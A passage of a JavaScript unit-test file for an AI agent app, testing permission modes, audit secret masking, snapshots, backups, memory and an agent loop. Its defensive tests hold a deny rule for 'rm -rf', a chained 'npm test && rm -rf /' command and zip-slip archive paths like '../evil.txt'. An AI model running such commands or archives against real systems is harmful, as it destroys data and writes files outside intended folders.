'use strict';
/**
 * Unit-тесты INFINITY-AGENT (встроенный node:test, без зависимостей): npm test.
 * Покрывают: разрешения и подтверждения, аудит, снапшоты/откат, git-инструменты,
 * учёт токенов, семантический слой (embeddings), бэкапы (ZIP), версионирование фактов,
 * параллельные вызовы инструментов, передачу изображений и fallback без зрения, fallback без embeddings.
 */
const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const fsp = fs.promises;
const os = require('os');
const path = require('path');
const { execFile } = require('child_process');

const { AuditLog } = require('../src/audit');
const { PermissionManager, RISKY_TOOLS, previewArgs } = require('../src/permissions');
const { SnapshotStore } = require('../src/snapshots');
const { TokenStats } = require('../src/tokenstats');
const { Embedder, cosine } = require('../src/embeddings');
const backupLib = require('../src/backup');
const { Memory } = require('../src/memory');
const { ToolRegistry } = require('../src/tools');
const { Agent, LoopGuard, detectCycleInfo, continuationReason } = require('../src/agent');
const { Reflector } = require('../src/reflection');
const { SkillStore } = require('../src/skills');
const { LiveChatStore, normalizeLiveChatConfig, buildLiveChatInstruction, isLiveChatSkip } = require('../src/livechat');
const gitTools = require('../src/builtin/git');
const gitUi = require('../src/git-ui');
const { ModelStore, migrateLegacyModels, maskModel } = require('../src/models');
const opencodeLib = require('../src/opencode');
const { ProfileStore, DEFAULT_PROFILE_ID } = require('../src/profiles');
const { SessionFolderStore } = require('../src/session-folders');
const { OnboardingStore } = require('../src/onboarding');
const { buildKnowledgeGraph } = require('../src/knowledge-graph');
const { encodeZimRoute, injectZimReaderHtml } = require('../src/zim-reader');
const { Engine } = require('../src/engine');
const { hasSurrogates, sanitizeSurrogates, sliceSafe, tailSafe, sliceRangeSafe, sanitizeDeep, safeJsonStringify } = require('../src/textsafe');
const goalsLib = require('../src/goals');
const customCmds = require('../src/customcommands');
const plansLib = require('../src/plans');
const {
  Curator, normalizeCuratorConfig, normalizeSupervisorVerdict, formatCuratorMessage,
  buildCuratorForcePrompt, summarizeReport, SHIPPED_SKILLS,
} = require('../src/curator');
const { UsageTracker } = require('../src/usage');
const voiceLib = require('../src/voice');
const { VoiceInstaller } = require('../src/voice-install');
const VoiceCore = require('../public/voice-core');

const ROOT = path.join(__dirname, '..');
const tmp = (tag) => fs.mkdtempSync(path.join(os.tmpdir(), `ferst-unit-${tag}-`));

test('permissions: режимы ask/auto/readonly и правила allow/deny', () => {
  const settings = { permissions: { mode: 'ask', rules: [] } };
  const pm = new PermissionManager({ getSettings: () => settings });
  // безопасные инструменты не требуют подтверждений
  assert.equal(pm.evaluate({ tool: 'read_file', argsPreview: 'path: a.txt' }).effect, 'allow');
  // рискованные в режиме ask: интерактивно — ask, без пользователя — deny
  assert.equal(pm.evaluate({ tool: 'run_command', argsPreview: 'command: dir', interactive: true }).effect, 'ask');
  const off = pm.evaluate({ tool: 'run_command', argsPreview: 'command: dir', interactive: false });
  assert.equal(off.effect, 'deny');
  assert.equal(off.code, 'unattended');
  // auto — всё можно
  settings.permissions.mode = 'auto';
  assert.equal(pm.evaluate({ tool: 'run_command', interactive: false }).effect, 'allow');
  // readonly — рискованное нельзя
  settings.permissions.mode = 'readonly';
  assert.equal(pm.evaluate({ tool: 'pc_keyboard', interactive: true }).effect, 'deny');
  // правила: allow с шаблоном, deny приоритетнее
  settings.permissions.mode = 'ask';
  settings.permissions.rules = [
    { tool: 'run_command', action: 'allow', pattern: '^npm (test|run build)' },
    { tool: 'run_command', action: 'deny', pattern: 'rm -rf' },
    { tool: 'create_tool', action: 'allow' },
  ];
  assert.equal(pm.evaluate({ tool: 'run_command', argsPreview: 'command: npm test', matchText: 'npm test', interactive: false }).effect, 'allow');
  assert.equal(pm.evaluate({ tool: 'run_command', argsPreview: 'command: npm test && rm -rf /', matchText: 'npm test && rm -rf /', interactive: false }).effect, 'deny');
  assert.equal(pm.evaluate({ tool: 'run_command', argsPreview: 'command: dir', interactive: true }).effect, 'ask');
  assert.equal(pm.evaluate({ tool: 'create_tool', argsPreview: 'name: foo', interactive: false }).effect, 'allow');
  // addRule / removeRule
  const saved = [];
  const pm2 = new PermissionManager({ getSettings: () => settings, onRulesChange: (r) => saved.push(r) });
  assert.equal(pm2.addRule({ tool: 'git_commit', action: 'allow' }), true);
  assert.equal(pm2.addRule({ tool: 'git_commit', action: 'allow' }), true); // дубль не плодится
  const rulesNow = saved[saved.length - 1];
  assert.equal(rulesNow.filter((r) => r.tool === 'git_commit').length, 1);
  assert.ok(pm2.removeRule(0));
  assert.ok(Object.keys(RISKY_TOOLS).includes('run_command'));
  const preview = previewArgs('run_command', { command: 'echo hi', extra: 'x' });
  assert.ok(preview.includes('echo hi'));
});

test('audit: запись, скрытие секретов, чтение хвоста', async () => {
  const dir = tmp('audit');
  const audit = new AuditLog(dir);
  const rec = audit.record({
    tool: 'run_command', args: { command: 'curl -H "Authorization: Bearer SECRET"', apiKey: 'sk-secret-123', token: 'tok' },
    decision: 'approved', approval: 'allow', ok: true, ms: 12, summary: 'ok',
  });
  assert.ok(rec.id);
  await audit.flush();
  const tail = await audit.tail(10);
  assert.equal(tail.length, 1);
  assert.equal(tail[0].args.apiKey, '[скрыто]');
  assert.equal(tail[0].args.token, '[скрыто]');
  const raw = fs.readFileSync(path.join(dir, 'data', 'audit.jsonl'), 'utf8');
  assert.ok(!raw.includes('sk-secret-123'));
  assert.ok(!raw.includes('"tok"'));
  const parsed = JSON.parse(raw.trim());
  assert.equal(parsed.tool, 'run_command');
  assert.equal(parsed.decision, 'approved');
});

test('snapshots: снапшот изменённого и созданного файла + откат', async () => {
  const dir = tmp('snap');
  const ws = path.join(dir, 'ws');
  fs.mkdirSync(ws, { recursive: true });
  const store = new SnapshotStore(dir);
  const fileA = path.join(ws, 'a.txt');
  fs.writeFileSync(fileA, 'до правки', 'utf8');
  const fileB = path.join(ws, 'b.txt');

  const recA = await store.record({ sessionId: 's1', toolCallId: 'c1', tool: 'edit_file', absPath: fileA, rootDir: ws });
  assert.ok(recA && recA.batchId && recA.existed === true);
  fs.writeFileSync(fileA, 'после правки', 'utf8');
  const recB = await store.record({ sessionId: 's1', toolCallId: 'c2', tool: 'write_file', absPath: fileB, rootDir: ws });
  assert.equal(recB.existed, false);
  fs.writeFileSync(fileB, 'новый файл', 'utf8');

  const r1 = await store.restore(recA.batchId, { sessionId: 's1' });
  assert.equal(r1.ok, true);
  assert.equal(fs.readFileSync(fileA, 'utf8'), 'до правки');
  assert.equal(fs.readFileSync(fileB, 'utf8'), 'новый файл');
  const r2 = await store.restore(recB.batchId);
  assert.equal(r2.ok, true);
  assert.equal(fs.existsSync(fileB), false);
  const list = await store.list({ sessionId: 's1' });
  assert.equal(list.length, 2);
  assert.equal((await store.restore('s-нет-такого')).ok, false);
});

test('session folders: создание/переименование/перемещение/удаление и персистентность', async () => {
  const dir = tmp('session-folders');
  const store = new SessionFolderStore({ root: dir });
  await store.init();
  assert.deepEqual(store.summary(), { folders: [], assignments: {} });
  const f1 = await store.createFolder('  Работа   над проектом ');
  assert.equal(f1.name, 'Работа над проектом');
  await assert.rejects(() => store.createFolder('работа над проектом'), /уже есть/i);
  await assert.rejects(() => store.createFolder('   '), /название/i);
  const f2 = await store.createFolder('Учёба');
  assert.equal(store.folders().length, 2);
  assert.equal(await store.moveSession('sess-1', f1.id), f1.id);
  await store.moveSession('sess-2', f1.id);
  await store.moveSession('sess-3', f2.id);
  assert.equal(store.folderOf('sess-1'), f1.id);
  await assert.rejects(() => store.moveSession('sess-1', 'f-missing'), /не найдена/i);
  await assert.rejects(() => store.moveSession('bad id!', f1.id), /id сессии/i);
  const renamed = await store.renameFolder(f2.id, 'Учёба 2026');
  assert.equal(renamed.name, 'Учёба 2026');
  await assert.rejects(() => store.renameFolder('f-nope', 'Неизвестно'), /не найдена/i);
  // персистентность: новый экземпляр читает тот же файл
  const store2 = new SessionFolderStore({ root: dir });
  await store2.init();
  assert.equal(store2.getFolder(f2.id).name, 'Учёба 2026');
  assert.equal(store2.folderOf('sess-3'), f2.id);
  assert.equal(store2.folderOf('sess-1'), f1.id);
  // удаление папки не удаляет сессии — только снимает привязку
  const removed = await store2.removeFolder(f1.id);
  assert.equal(removed.folder.id, f1.id);
  assert.equal(removed.moved, 2);
  assert.equal(store2.getFolder(f1.id), null);
  assert.equal(store2.folderOf('sess-1'), null);
  assert.equal(store2.folderOf('sess-3'), f2.id);
  // перенос в корень и снятие привязки
  await store2.moveSession('sess-1', f2.id);
  assert.equal(store2.folderOf('sess-1'), f2.id);
  await store2.moveSession('sess-1', null);
  assert.equal(store2.folderOf('sess-1'), null);
  assert.equal(await store2.unassign('sess-3'), true);
  assert.equal(await store2.unassign('sess-3'), false);
  assert.equal(store2.folderOf('sess-3'), null);
  // повреждённый файл не роняет загрузку
  const dir2 = tmp('session-folders-bad');
  fs.mkdirSync(path.join(dir2, 'data'), { recursive: true });
  fs.writeFileSync(path.join(dir2, 'data', 'session-folders.json'), '{broken json', 'utf8');
  const store3 = new SessionFolderStore({ root: dir2 });
  await store3.init();
  assert.deepEqual(store3.summary(), { folders: [], assignments: {} });
});

test('knowledge graph: узлы/связи фактов, тегов, сессий и тематических саммари + ZIM-маршруты', () => {
  const facts = [
    { id: 1, subject: 'Проект Aurora', attribute: 'стек', value: 'Rust + Tauri', tags: ['Rust', 'desktop'], confidence: 0.9, status: 'active', sessionId: 's1', updatedAt: 1700000000000 },
    { id: 2, subject: 'Проект Aurora', attribute: 'автор', value: 'Пользователь', tags: ['Rust'], confidence: 0.8, status: 'active', sessionId: 's1' },
    { id: 3, subject: 'Пользователь', attribute: 'город', value: 'Москва', tags: ['быт'], confidence: 0.7, status: 'active', sessionId: 's2' },
    { id: 4, subject: 'Старый', attribute: 'x', value: 'y', tags: [], status: 'superseded', sessionId: 's2' },
  ];
  const summaries = [
    { id: 10, level: 'session', sessionId: 's1', title: 'Сессия: Aurora', content: 'Работа над Aurora', updatedAt: 1700000001000 },
    { id: 11, level: 'topic', sessionId: null, title: 'Rust и музыка', content: 'Aurora Player на Rust', updatedAt: 1700000002000 },
    { id: 12, level: 'turn', sessionId: 's1', title: 'ход', content: 'Обсудили стек' },
  ];
  const g = buildKnowledgeGraph({ facts, summaries, sessionTitles: { s1: 'Аврора' } });
  const byType = (t) => g.nodes.filter((n) => n.type === t);
  assert.equal(byType('fact').length, 3, 'superseded-факт не попадает в граф');
  assert.equal(byType('subject').length, 2);
  assert.equal(byType('tag').length, 3);
  assert.equal(byType('session').length, 2);
  assert.equal(byType('summary').length, 2, 'саммари ходов скрыто по умолчанию');
  assert.equal(g.nodes.find((n) => n.id === 'session:s1').label, 'Аврора');
  assert.equal(g.stats.turnsIncluded, false);
  const linkKey = (l) => `${l.source}->${l.target}:${l.type}`;
  const keys = new Set(g.links.map(linkKey));
  assert.ok(keys.has('subject:Проект Aurora->fact:1:has_fact'));
  assert.ok(keys.has('fact:1->tag:rust:tagged'));
  assert.ok(keys.has('fact:3->session:s2:in_session'));
  assert.ok(keys.has('summary:10->session:s1:summarizes'));
  assert.ok(g.links.some((l) => l.type === 'related' && l.source === 'summary:11'), 'тематическое саммари связано по ключевым словам');
  const ids = new Set(g.nodes.map((n) => n.id));
  assert.ok(g.links.every((l) => ids.has(l.source) && ids.has(l.target)), 'в связях нет висячих узлов');
  assert.ok(g.nodes.every((n) => Array.isArray(n.tags) || n.type !== 'fact'));
  assert.ok(g.nodes.find((n) => n.id === 'subject:Проект Aurora').degree >= 2);
  const g2 = buildKnowledgeGraph({ facts, summaries, includeTurns: true });
  assert.equal(g2.nodes.filter((n) => n.type === 'summary').length, 3, 'с turns=1 добавляются саммари ходов');
  assert.ok(g2.stats.turn !== undefined || g2.nodes.some((n) => n.type === 'summary' && n.level === 'turn'));
  // ZIM helpers
  assert.equal(encodeZimRoute('C', '1С:ERP/Смета 2'), 'C/1%D0%A1%3AERP/%D0%A1%D0%BC%D0%B5%D1%82%D0%B0%202');
  const html = injectZimReaderHtml('<html><head><base href="/x/"><link href="/_mw_/a.css"></head><body><a href="Статья">ok</a><img src="./_res_/i.png"></body></html>', { viewBase: '/library-view/tok/', ns: 'C' });
  assert.ok(!/<base\b/i.test(html));
  assert.ok(html.includes('href="/library-view/tok/zim/C/_mw_/a.css"'));
  assert.ok(html.includes('href="Статья"'), 'относительные ссылки остаются относительными');
  assert.ok(html.includes('id="ferst-zim-reader-css"') && html.includes('id="ferst-zim-bridge"'));
});

test('tools: подтверждения, отказ, «разрешить всегда», аудит и откат правок', async () => {
  const dir = tmp('tools');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const rulesSaves = [];
  const permissions = new PermissionManager({ getSettings: () => settings, onRulesChange: (rules) => { settings.permissions.rules = rules; rulesSaves.push(rules); } });
  const audit = new AuditLog(dir);
  const snapshots = new SnapshotStore(dir);
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions, audit, snapshots });
  await registry.init();
  const session = { id: 'sess-1', workspace: dir };

  // write_file не требует подтверждения и делает снапшот
  fs.writeFileSync(path.join(dir, 'note.txt'), 'версия 1', 'utf8');
  const w1 = await registry.execute('write_file', JSON.stringify({ path: 'note.txt', content: 'версия 2' }), { session, toolCallId: 'call-w1' });
  assert.equal(w1.ok, true);
  assert.ok(w1.snapshot && w1.snapshot.batchId, 'снапшот должен быть создан');
  assert.equal(fs.readFileSync(path.join(dir, 'note.txt'), 'utf8'), 'версия 2');
  const restored = await snapshots.restore(w1.snapshot.batchId, { sessionId: session.id });
  assert.equal(restored.ok, true);
  assert.equal(fs.readFileSync(path.join(dir, 'note.txt'), 'utf8'), 'версия 1');

  // run_command без confirm (как в cron) — запрещён политикой
  const deniedUnattended = await registry.execute('run_command', JSON.stringify({ command: 'echo hi' }), { session });
  assert.equal(deniedUnattended.ok, false);
  assert.equal(deniedUnattended.denied, true);
  assert.match(deniedUnattended.error, /требует подтверждения/);

  // run_command с подтверждением allow — выполняется
  const confirmCalls = [];
  const confirmAllow = async (p) => { confirmCalls.push(p); return { decision: 'allow' }; };
  const ran = await registry.execute('run_command', JSON.stringify({ command: 'echo ferst-ok' }), { session, confirm: confirmAllow, toolCallId: 'call-c1' });
  assert.equal(ran.ok, true);
  assert.match(ran.result, /ferst-ok/);
  assert.equal(confirmCalls.length, 1);
  assert.equal(confirmCalls[0].tool, 'run_command');
  assert.match(confirmCalls[0].argsPreview, /echo ferst-ok/);

  // отказ пользователя — вызов не выполняется, агенту возвращается ОТКАЗ ПОЛЬЗОВАТЕЛЯ
  const denied = await registry.execute('run_command', JSON.stringify({ command: 'echo never' }), { session, confirm: async () => ({ decision: 'deny' }) });
  assert.equal(denied.ok, false);
  assert.match(denied.error, /ОТКАЗ ПОЛЬЗОВАТЕЛЯ/);

  // «Разрешить всегда» — добавляет правило, повторный вызов проходит без вопроса
  const repoDir = path.join(dir, 'gitrepo');
  fs.mkdirSync(repoDir, { recursive: true });
  const repoSession = { id: session.id, workspace: repoDir };
  const firstInit = await registry.execute('git_init', '{}', { session: repoSession, confirm: async () => ({ decision: 'always' }) });
  assert.equal(firstInit.ok, true, 'после подтверждения git_init выполняется (или сообщает об отсутствии git)');
  let askedAgain = 0;
  const secondInit = await registry.execute('git_init', '{}', { session: repoSession, confirm: async () => { askedAgain++; return { decision: 'deny' }; } });
  assert.equal(askedAgain, 0, 'после «Разрешить всегда» подтверждение не запрашивается');
  assert.equal(secondInit.ok, true);
  assert.ok(settings.permissions.rules.some((r) => r.tool === 'git_init' && r.action === 'allow'));
  assert.ok(rulesSaves.length >= 1);
  // режим «Разрешить всё» — опасный инструмент выполняется без запроса подтверждения
  settings.permissions.mode = 'auto';
  let autoAsked = 0;
  const autoRun = await registry.execute('run_command', JSON.stringify({ command: 'echo ferst-auto-ok' }), {
    session, confirm: async () => { autoAsked++; return { decision: 'deny' }; },
  });
  assert.equal(autoRun.ok, true);
  assert.match(autoRun.result, /ferst-auto-ok/);
  assert.equal(autoAsked, 0, 'в режиме auto подтверждение не запрашивается');
  // инструмент в режиме только чтение — запрещён
  settings.permissions.mode = 'readonly';
  const ro = await registry.execute('run_command', JSON.stringify({ command: 'echo x' }), { session, confirm: confirmAllow });
  assert.equal(ro.ok, false);
  assert.match(ro.error, /Только чтение|только чтение/);

  await audit.flush();
  const entries = await audit.tail(50);
  const toolsLogged = entries.map((e) => `${e.tool}:${e.decision}:${e.ok}`);
  assert.ok(toolsLogged.some((x) => x === 'write_file:safe:true'));
  assert.ok(toolsLogged.some((x) => x.startsWith('run_command:unattended:false')));
  assert.ok(toolsLogged.some((x) => x === 'run_command:approved:true'));
  assert.ok(toolsLogged.some((x) => x === 'run_command:denied:false'));
  assert.ok(entries.some((e) => e.tool === 'git_init' && e.approval === 'always' && e.decision === 'approved'));
  assert.ok(entries.some((e) => e.tool === 'run_command' && e.decision === 'readonly' && e.ok === false));
});

test('tokenstats: учёт токенов, стоимость, персистентность', async () => {
  const dir = tmp('tokens');
  const pricing = { inputPer1M: 1, outputPer1M: 2 };
  const ts = new TokenStats(dir, { getPricing: () => pricing });
  await ts.init();
  ts.record({ sessionId: 's1', model: 'm1', promptTokens: 1000000, completionTokens: 500000 });
  ts.record({ sessionId: 's1', model: 'm1', promptTokens: 100, completionTokens: 50, estimated: true });
  ts.record({ sessionId: 's2', model: 'm2', promptTokens: 10, completionTokens: 20 });
  const sum = ts.summary();
  assert.equal(sum.total.requests, 3);
  assert.equal(sum.total.prompt, 1000110);
  assert.equal(sum.total.completion, 500070);
  assert.equal(sum.total.estimated, 1);
  assert.equal(sum.byModel.m1.requests, 2);
  assert.ok(Math.abs(sum.costUsd - (1.00011 * 1 + 0.50007 * 2)) < 1e-6);
  assert.equal(ts.session('s1').requests, 2);
  await ts.save();
  const ts2 = new TokenStats(dir, { getPricing: () => pricing });
  await ts2.init();
  assert.equal(ts2.summary().total.requests, 3);
  await ts2.reset();
  assert.equal(ts2.summary().total.requests, 0);
});

test('embeddings: косинус, выключенный режим и гибридный поиск по смыслу', async () => {
  assert.ok(Math.abs(cosine([1, 0, 0], [1, 0, 0]) - 1) < 1e-9);
  assert.ok(Math.abs(cosine([1, 0, 0], [0, 1, 0])) < 1e-9);
  assert.equal(cosine([1, 0], [1, 0, 0]), 0);

  // выключенный embedder не мешает: available=false, embed бросает ошибку
  const off = new Embedder({ getConfig: () => ({ enabled: false, baseUrl: 'http://127.0.0.1:9' }) });
  assert.equal(off.available(), false);
  await assert.rejects(() => off.embed(['x']), /выключены/);

  // конфиг читается динамически
  let enabled = false;
  const e2 = new Embedder({ getConfig: () => ({ enabled, model: 'm', baseUrl: 'http://x' }) });
  assert.equal(e2.available(), false);
  enabled = true;
  assert.equal(e2.available(), true);
  assert.equal(e2.status().model, 'm');

  // память: семантический поиск находит заметку без лексического совпадения
  const dir = tmp('emb');
  const memory = new Memory(dir, { getWorkspace: () => dir });
  await memory.init();
  await memory.writeNote({ title: 'Питомец', content: 'У меня живёт кот Барсик, ему 5 лет', tags: ['семья'], file: 'PETS.md' });
  // без embedder: поиск по слову «кошка» ничего не находит (лексического совпадения нет)
  const ftsOnly = await memory.searchHybrid('кошка', 5);
  assert.equal(ftsOnly.length, 0, 'без embeddings лексический поиск не должен находить «кота» по запросу «кошка»');

  const fakeEmbedder = {
    config: () => ({ model: 'fake-emb' }),
    available: () => true,
    status: () => ({ enabled: true, model: 'fake-emb', available: true, calls: 1 }),
    async embed(texts) {
      return texts.map((t) => {
        const s = String(t).toLowerCase();
        if (/кошк|кот\b|кота|котик|питомец|барсик/.test(s)) return [1, 0, 0];
        if (/машин|автомобил|авто\b/.test(s)) return [0, 1, 0];
        return [0, 0, 1];
      });
    },
  };
  memory.embedder = fakeEmbedder;
  const sem = await memory.searchHybrid('кошка', 5);
  assert.ok(sem.length >= 1, 'семантический поиск должен найти заметку про кота');
  assert.ok(sem[0].snippet.includes('Барсик'));
  assert.ok(String(sem[0].via).includes('sem'));
  assert.ok(sem[0].file.includes('PETS.md'));
  assert.ok(memory.semanticStatus().indexed >= 1, 'векторы должны сохраниться в SQLite');

  // устаревший/недоступный embedder → тихий фолбэк на FTS
  memory.embedder = { config: () => ({ model: 'fake-emb' }), available: () => true, status: () => ({}), async embed() { throw new Error('offline'); } };
  const fb = await memory.searchHybrid('кошка', 5);
  assert.equal(fb.length, 0);
  memory.close();
});

test('memory: версии фактов и поиск recall', async () => {
  const dir = tmp('mem');
  const memory = new Memory(dir, { getWorkspace: () => dir });
  await memory.init();
  const a = memory.upsertFact({ subject: 'Пользователь', attribute: 'любимый_язык', value: 'Python', tags: ['предпочтения'] });
  assert.equal(a.action, 'added');
  const a2 = memory.upsertFact({ subject: 'Пользователь', attribute: 'любимый_язык', value: 'Python' });
  assert.equal(a2.action, 'unchanged');
  const b = memory.upsertFact({ subject: 'Пользователь', attribute: 'любимый_язык', value: 'TypeScript', tags: ['предпочтения'], reason: 'перешёл на TS' });
  assert.equal(b.action, 'superseded');
  assert.equal(b.previous.value, 'Python');
  assert.equal(b.fact.value, 'TypeScript');
  const hits = await memory.searchHybrid('любимый язык программирования', 5, { kinds: ['facts'] });
  assert.ok(hits.some((r) => r.kind === 'fact' && r.value === 'TypeScript'));
  assert.ok(!hits.some((r) => r.kind === 'fact' && r.value === 'Python'), 'устаревший факт не должен быть активным');
  const hist = memory.factHistory('Пользователь', 'любимый_язык');
  assert.ok(hist.length >= 2);
  memory.close();
});

test('backup: ZIP туда-обратно, экспорт без секретов и восстановление', async () => {
  const dir = tmp('backup');
  fs.mkdirSync(path.join(dir, 'data', 'sessions'), { recursive: true });
  fs.mkdirSync(path.join(dir, 'data', 'memory'), { recursive: true });
  fs.mkdirSync(path.join(dir, 'skills'), { recursive: true });
  fs.mkdirSync(path.join(dir, 'tools'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'data', 'sessions', 's1.json'), JSON.stringify({ id: 's1', messages: [] }), 'utf8');
  fs.writeFileSync(path.join(dir, 'data', 'memory', 'MEMORY.md'), '# память', 'utf8');
  fs.writeFileSync(path.join(dir, 'skills', 'x.md'), 'навык-версия-1', 'utf8');
  fs.writeFileSync(path.join(dir, 'tools', 'mytool.js'), 'module.exports = {};', 'utf8');
  const settings = { mode: 'local', local: { baseUrl: 'http://localhost:8080', model: 'm', apiKey: 'SECRET-KEY' }, cloud: { baseUrl: 'https://api.openai.com', model: null, apiKey: '' }, workspace: null };
  fs.writeFileSync(path.join(dir, 'data', 'settings.json'), JSON.stringify(settings), 'utf8');

  // ZIP roundtrip
  const zip = backupLib.buildZip([{ name: 'a/б.txt', data: Buffer.from('привет', 'utf8') }, { name: 'b.bin', data: Buffer.from([1, 2, 3]) }]);
  const entries = backupLib.readZip(zip);
  assert.equal(entries.length, 2);
  assert.equal(entries[0].name, 'a/б.txt');
  assert.equal(entries[0].data.toString('utf8'), 'привет');
  assert.deepEqual([...entries[1].data], [1, 2, 3]);

  // создание бэкапа без секретов
  const b = await backupLib.createBackup({ root: dir, settings, memory: null });
  assert.equal(b.ok, true);
  assert.ok(b.name.endsWith('.zip'));
  const list = await backupLib.listBackups(dir);
  assert.equal(list.length, 1);
  const { data } = await backupLib.readBackupFile(dir, b.name);
  const inZip = backupLib.readZip(data);
  const names = inZip.map((e) => e.name);
  assert.ok(names.includes('data/sessions/s1.json'));
  assert.ok(names.includes('skills/x.md'));
  assert.ok(names.includes('tools/mytool.js'));
  const expSettings = JSON.parse(inZip.find((e) => e.name === 'data/settings.json').data.toString('utf8'));
  assert.equal(expSettings.local.apiKey, '');
  assert.ok(!data.toString('utf8').includes('SECRET-KEY'), 'ключ не должен попасть в архив без includeSecrets');

  // портим файлы и восстанавливаем
  fs.writeFileSync(path.join(dir, 'skills', 'x.md'), 'испорчено', 'utf8');
  fs.unlinkSync(path.join(dir, 'data', 'sessions', 's1.json'));
  // в текущих настройках на диске — актуальный ключ (в бэкапе ключа нет — должен сохраниться)
  settings.local.apiKey = 'CURRENT-KEY';
  fs.writeFileSync(path.join(dir, 'data', 'settings.json'), JSON.stringify(settings), 'utf8');
  const rr = await backupLib.restoreBackup({ root: dir, zipBuffer: data });
  assert.equal(rr.restored.includes('skills/x.md'), true);
  assert.equal(fs.readFileSync(path.join(dir, 'skills', 'x.md'), 'utf8'), 'навык-версия-1');
  assert.equal(JSON.parse(fs.readFileSync(path.join(dir, 'data', 'sessions', 's1.json'), 'utf8')).id, 's1');
  const after = JSON.parse(fs.readFileSync(path.join(dir, 'data', 'settings.json'), 'utf8'));
  assert.equal(after.local.apiKey, 'CURRENT-KEY', 'отсутствующий в бэкапе ключ не должен затираться');

  // путь вне разрешённых (zip-slip) игнорируется
  const evil = backupLib.buildZip([{ name: '../evil.txt', data: Buffer.from('x') }, { name: 'skills/ok.md', data: Buffer.from('ok') }]);
  const rr2 = await backupLib.restoreBackup({ root: dir, zipBuffer: evil });
  assert.ok(rr2.skipped.includes('../evil.txt'));
  assert.ok(rr2.restored.includes('skills/ok.md'));
  assert.equal(fs.existsSync(path.join(dir, '..', 'evil.txt')), false);
  assert.equal(backupLib.sanitizeBackupName('../x.zip'), 'x.zip'); // путь отбрасывается, остаётся безопасное имя
  assert.equal(backupLib.sanitizeBackupName('..\\..\\evil.bat'), null);
  assert.equal(backupLib.sanitizeBackupName('ferst-backup-20260101-120000.zip'), 'ferst-backup-20260101-120000.zip');
});

test('git tools: init, status, add, commit, log, diff', async (t) => {
  const dir = tmp('git');
  const byName = Object.fromEntries(gitTools.map((x) => [x.name, x]));
  const ctx = { root: dir };
  const probe = await new Promise((resolve) => execFile('git', ['--version'], { windowsHide: true }, (err) => resolve(!err)));
  if (!probe) { t.skip('git не установлен'); return; }
  await new Promise((resolve) => execFile('git', ['config', '--global', 'user.email'], { windowsHide: true }, () => resolve()));
  // изолируем конфиг от глобального: задаём локальные user.name/email после init
  const initRes = await byName.git_init.execute({}, ctx);
  assert.match(String(initRes), /Initialized|git init|инициализирован/i);
  assert.ok(fs.existsSync(path.join(dir, '.gitignore')));
  const again = await byName.git_init.execute({}, ctx);
  assert.match(String(again), /уже инициализирован/i);
  await new Promise((resolve) => execFile('git', ['config', 'user.email', 'agent@example.test'], { cwd: dir, windowsHide: true }, () => resolve()));
  await new Promise((resolve) => execFile('git', ['config', 'user.name', 'INFINITY-AGENT Test'], { cwd: dir, windowsHide: true }, () => resolve()));
  fs.writeFileSync(path.join(dir, 'hello.txt'), 'привет мир\n', 'utf8');
  const st1 = await byName.git_status.execute({}, ctx);
  assert.match(String(st1), /hello\.txt/);
  await byName.git_add.execute({ paths: ['hello.txt'] }, ctx);
  const stat = await byName.git_diff.execute({ staged: true, stat: true }, ctx);
  assert.match(String(stat), /hello\.txt/);
  const commit = await byName.git_commit.execute({ message: 'Добавить hello.txt' }, ctx);
  assert.match(String(commit), /Коммит создан/);
  const log = await byName.git_log.execute({ limit: 5 }, ctx);
  assert.match(String(log), /Добавить hello\.txt/);
  fs.writeFileSync(path.join(dir, 'hello.txt'), 'привет мир\nвторая строка\n', 'utf8');
  const diff = await byName.git_diff.execute({}, ctx);
  assert.match(String(diff), /вторая строка/);
  const st2 = await byName.git_status.execute({}, ctx);
  assert.match(String(st2), /hello\.txt/);
});

/* ---------------- Цикл агента с mock-движком ---------------- */

function makeUsage(prompt = 10, completion = 5) { return { prompt_tokens: prompt, completion_tokens: completion }; }

test('agent: параллельные read-only вызовы, учёт токенов и финальный ответ', async () => {
  const dir = tmp('agent');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const permissions = new PermissionManager({ getSettings: () => settings });
  const audit = new AuditLog(dir);
  const snapshots = new SnapshotStore(dir);
  const tokenStats = new TokenStats(dir);
  await tokenStats.init();
  const memory = new Memory(dir, { getWorkspace: () => dir });
  await memory.init();
  const registry = new ToolRegistry({ root: dir, memory, getSettings: () => settings, permissions, audit, snapshots, tokenStats });
  await registry.init();
  fs.writeFileSync(path.join(dir, 'one.txt'), 'содержимое-1', 'utf8');
  fs.writeFileSync(path.join(dir, 'two.txt'), 'содержимое-2', 'utf8');

  const engineCalls = [];
  const responses = [
    {
      content: '', reasoning: '', usage: makeUsage(20, 7), finish_reason: 'tool_calls', timing: {},
      tool_calls: [
        { id: 'call_a', type: 'function', function: { name: 'read_file', arguments: JSON.stringify({ path: 'one.txt' }) } },
        { id: 'call_b', type: 'function', function: { name: 'read_file', arguments: JSON.stringify({ path: 'two.txt' }) } },
      ],
    },
    { content: 'Готово: оба файла прочитаны.', reasoning: '', tool_calls: [], usage: makeUsage(30, 9), finish_reason: 'stop', timing: {} },
  ];
  const engine = { model: 'mock-model', contextLength: 100000, async chat(opts) { engineCalls.push(opts); return responses.shift(); } };
  const agent = new Agent({ engine, registry, memory, tokenStats });
  const events = [];
  const session = { id: 'sess-agent-1', title: 't', messages: [], workspace: dir };
  const final = await agent.run({ session, userMessage: 'прочитай два файла', onEvent: (e) => events.push(e) });
  assert.equal(final, 'Готово: оба файла прочитаны.');
  assert.equal(engineCalls.length, 2);
  // оба инструмента вызваны, результаты обоих попали в сообщения модели во втором вызове
  const second = engineCalls[1].messages;
  const toolMsgs = second.filter((m) => m.role === 'tool');
  assert.equal(toolMsgs.length, 2);
  assert.ok(toolMsgs[0].content.includes('содержимое-1'));
  assert.ok(toolMsgs[1].content.includes('содержимое-2'));
  // порядок SSE-событий: оба tool_call идут до tool_result
  const names = events.map((e) => e.type);
  const firstResult = names.indexOf('tool_result');
  assert.ok(names.indexOf('tool_call') < firstResult);
  assert.equal(names.filter((n) => n === 'tool_call').length, 2);
  assert.equal(names.filter((n) => n === 'tool_result').length, 2);
  const doneEv = events.find((e) => e.type === 'done');
  assert.ok(doneEv && doneEv.metrics.calls === 2);
  // метрики каждого вызова приходят сразу (model_usage), не дожидаясь конца хода
